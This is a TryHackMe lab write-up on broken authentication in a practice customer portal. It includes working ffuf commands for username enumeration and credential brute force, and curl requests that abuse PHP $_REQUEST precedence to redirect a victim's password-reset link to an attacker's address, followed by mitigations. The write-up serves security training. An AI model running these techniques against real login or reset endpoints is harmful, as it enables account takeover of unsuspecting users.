# Authentication Bypass — Username Enumeration, Brute Force & Logic Flaw

**Category:** Web Application Security — Broken Authentication (OWASP Top 10)
**Platform:** TryHackMe
**Target:** `customers` portal on `10.128.152.163` (`acmeitsupport.thm`)

## Overview

This write-up walks through three escalating authentication weaknesses found in a customer portal: username enumeration via a signup form, a password brute-force against the discovered valid usernames, and — the most interesting finding — a server-side logic flaw that lets an attacker hijack a legitimate user's password-reset flow without ever knowing their password.

## 1. Username Enumeration

The signup endpoint leaks whether a username is already registered, based on the response message. This is fuzzed with `ffuf` against a username wordlist, filtering for the "username already exists" response:

```bash
ffuf -w /usr/share/wordlists/SecLists/Usernames/Names/names.txt \
  -X POST \
  -d "username=FUZZ&email=x&password=x&cpassword=x" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -u http://10.128.152.163/customers/signup \
  -mr "username already exists"
```

`-mr` ("match regex") keeps only the requests whose response confirms the username is taken, producing a list of valid, in-use accounts.

## 2. Password Brute Force

With a list of confirmed valid usernames, `ffuf`'s **clustered-bomb** mode (`W1`, `W2`) tries every username/password combination against the login endpoint:

```bash
ffuf -w valid_usernames.txt:W1,/usr/share/wordlists/seclists/Passwords/Common-Credentials/10-million-password-list-top-100.txt:W2 \
  -X POST \
  -d "username=W1&password=W2" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -u http://10.128.152.163/customers/login \
  -fc 200
```

`-fc 200` filters out the default "login failed" response code, surfacing only the request(s) that behave differently — i.e., a successful login.

## 3. Logic Flaw — Password Reset Hijack via `$_REQUEST`

This is the core finding. The backend is written in PHP and uses the `$_REQUEST` superglobal to read the `email` parameter instead of explicitly using `$_GET` or `$_POST`.

**The flaw:**
- `$_REQUEST` merges GET and POST data, and PHP gives **POST data priority** when the same parameter name appears in both.
- The account-existence check runs against whichever `email` value is resolved — and because POST wins, that check can be satisfied by the URL's GET value while the *actual* value used afterward comes from POST.

**The attack, step by step:**

1. Use the **GET** parameter to specify a legitimate, known account so the server's "does this account exist" check passes:

   ```bash
   curl 'http://10.128.152.163/customers/reset?email=robert%40acmeitsupport.thm' \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     -d 'username=robert'
   ```

2. Add an `email` field to the **POST** body as well, pointing to an attacker-controlled address. Because POST overrides GET in `$_REQUEST`, the server verifies Robert's account but sends the reset token to the attacker's inbox instead:

   ```bash
   curl 'http://10.128.152.163/customers/reset?email=robert@acmeitsupport.thm' \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     -d 'username=robert&email=attacker@hacker.com'
   ```

**The result:** the server validates that Robert's account exists, but — following PHP's POST-over-GET priority in `$_REQUEST` — delivers the password-reset link to the attacker's email address instead of Robert's. The attacker never needed Robert's password or email access; only his username.

## Key Takeaways

- **Error messages are a side channel.** A signup form that distinguishes "username taken" from "invalid input" is enough to enumerate valid accounts at scale.
- **Rate-limiting and account lockout matter.** Neither the username-enumeration nor the brute-force endpoint showed any throttling.
- **Never use `$_REQUEST` for security-sensitive logic.** Relying on PHP's GET/POST merge order instead of explicitly reading from `$_POST` (or `$_GET`) creates exactly the kind of parameter-precedence confusion abused here — a textbook **HTTP Parameter Pollution / source-confusion** vulnerability.
- Business logic flaws like this often don't trip any WAF or signature-based detection — they look like "normal" requests to the exact endpoints the app expects.

## Mitigation

- Return generic, identical responses for both existing and non-existing usernames/emails on signup and password-reset endpoints.
- Implement rate-limiting / CAPTCHA / account lockout on signup, login, and password-reset endpoints.
- Explicitly use `$_POST` or `$_GET` (never `$_REQUEST`) when handling user-identity-sensitive parameters, and reject requests that supply the same parameter in both GET and POST.
- Bind password-reset tokens strictly to the account identified at the start of the flow — re-validate the destination email server-side before sending, rather than trusting whichever value was last parsed.

## Tools Used

- `ffuf` — username enumeration and credential brute force
- `curl` — manual exploitation of the business-logic flaw

---
*Write-up by Fathy Nasef — Red Team / Penetration Testing practice notes.*
